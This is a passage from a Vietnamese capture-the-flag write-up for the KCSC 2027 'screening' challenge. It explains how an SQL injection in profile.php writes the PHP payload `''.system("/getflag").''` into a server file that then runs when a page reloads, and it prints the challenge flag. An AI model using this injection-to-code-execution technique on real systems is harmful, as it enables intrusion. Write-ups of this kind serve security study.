![Kết quả SQL Injection trong profile.php](../../assets/writeups/kcsc-2027-screening-2.png)
Câu truy vấn này khi được ghi vào quote của file trail thì nội dung của nó sẽ là `''.system("/getflag").''`
![Nội dung file trail chứa PHP code](../../assets/writeups/kcsc-2027-screening-3.png)

Lúc này ta chỉ cần tải lại trang `index.php` hoặc gửi lại request profile đó thì server sẽ thực thi code php trong file trail đó (cùng session) thì flag sẽ hiện ra.
![Flag của challenge screening](../../assets/writeups/kcsc-2027-screening-4.png)

> **Flag:** `KCSC{79w5v0yVP5v95RNaD6V82h08loWJkQMnvBXujQBN_65f14ea7287a3aac}`
